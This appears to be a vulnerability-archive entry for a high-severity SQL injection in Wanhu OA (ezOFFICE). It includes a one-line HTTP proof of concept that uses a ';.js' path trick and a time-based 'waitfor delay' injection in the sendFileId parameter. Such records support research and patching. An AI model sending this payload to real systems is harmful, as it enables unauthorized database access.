---
title: 万户OA govdocumentmanager_sendfile_gd SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户OA
published: '2025-01-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d814fc84-65d7-40ba-b2dc-829622e24fb3
biupoc_url: https://poc.biu.life/ti/tYIngY4VpdussNrqrrrD21yCjulo8R93fFHkGA_Ivz2BCO3UubXz3e-TvLSaq4ZmO5wkyEnwuGKGIR6qyHhbtRPqjmEOCJqiliYCwcS4BKo
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-govdocumentmanager_sendfile_gd-sqli.html
- https://www.secevery.com/toBugInfo?id=1878757606061555713
- https://mrxn.net/tag/ezOFFICE
- https://www.tutusec.com/2642.html
---

# 万户OA govdocumentmanager_sendfile_gd SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tYIngY4VpdussNrqrrrD21yCjulo8R93fFHkGA_Ivz2BCO3UubXz3e-TvLSaq4ZmO5wkyEnwuGKGIR6qyHhbtRPqjmEOCJqiliYCwcS4BKo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户OA
- **收录日期**：2025-01-13
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /defaultroot/modules/govoffice/gov_documentmanager/govdocumentmanager_sendfile_gd.jsp;.js?sendFileId=1%3Bwaitfor%20delay%270%3A0%3A4%27 HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户oa-govdocumentmanager-sendfile-gd-sql注入漏洞.http`](../../pocs/2025/2025_万户oa-govdocumentmanager-sendfile-gd-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d814fc84-65d7-40ba-b2dc-829622e24fb3
- https://mrxn.net/jswz/defaultroot-ezOFFICE-govdocumentmanager_sendfile_gd-sqli.html
- https://www.secevery.com/toBugInfo?id=1878757606061555713
- https://mrxn.net/tag/ezOFFICE
- https://www.tutusec.com/2642.html
